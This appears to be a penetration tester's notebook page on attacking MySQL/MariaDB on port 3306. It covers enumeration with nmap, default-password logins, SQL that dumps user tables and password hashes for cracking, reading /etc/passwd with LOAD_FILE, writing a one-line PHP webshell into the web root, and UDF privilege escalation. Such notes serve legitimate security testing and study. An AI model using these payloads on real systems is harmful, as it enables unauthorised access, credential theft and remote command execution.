---
tags: [service]
---
# 3306 - MySQL / MariaDB

> Usually reached *through* a web app (SQLi), sometimes directly. Value: dump creds, read/write files, and
> occasionally UDF-based RCE.
> Related: [[SQL Injection]] · [[Password Attacks MOC]] · [[Local and Remote File Inclusion]]

## Connect
```bash
nmap -p3306 -sV --script "mysql-info,mysql-empty-password,mysql-users,mysql-databases" $IP
mysql -h $IP -u root -p            # try root with blank / 'root' / 'toor'
mysql -h $IP -u root --skip-ssl -p
```
Direct external MySQL is often firewalled; more commonly you reach it as the web DB user via [[SQL Injection]].

## Enumerate once connected
```sql
SELECT version(); SELECT current_user();
SHOW DATABASES;
USE appdb; SHOW TABLES;
SELECT * FROM users;                      -- dump the credentials table
SELECT user,authentication_string FROM mysql.user;   -- password hashes to crack
```
Crack hashes with hashcat/john → reuse everywhere. → [[Password Attacks MOC]]

## File read / write (needs FILE privilege)
```sql
SELECT LOAD_FILE('/etc/passwd');                       -- read files
SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/sh.php';   -- write webshell
SHOW VARIABLES LIKE 'secure_file_priv';                -- '' = writes allowed anywhere
```
Writing a PHP webshell into the web root (if you know the path and it's writable) is a clean foothold. →
[[File Upload Attacks]] · [[Reverse and Bind Shells]]

## UDF exploitation (privesc, if MySQL runs as root)
If `mysqld` runs as root and you have FILE/INSERT on `mysql`, you can load a **User-Defined Function** that
executes shell commands as root (`lib_mysqludf_sys` / `sys_exec`). `searchsploit mysql udf`. Situational but a
real Linux privesc. → [[Linux PrivEsc MOC]]

## Pitfalls
- Direct 3306 usually firewalled — don't over-invest before checking the web app's DB access.
- `secure_file_priv` set → `INTO OUTFILE` restricted; check the variable before trying.
- Password hashes are old `mysql_native_password` (crackable) vs `caching_sha2` — note the type for hashcat mode.
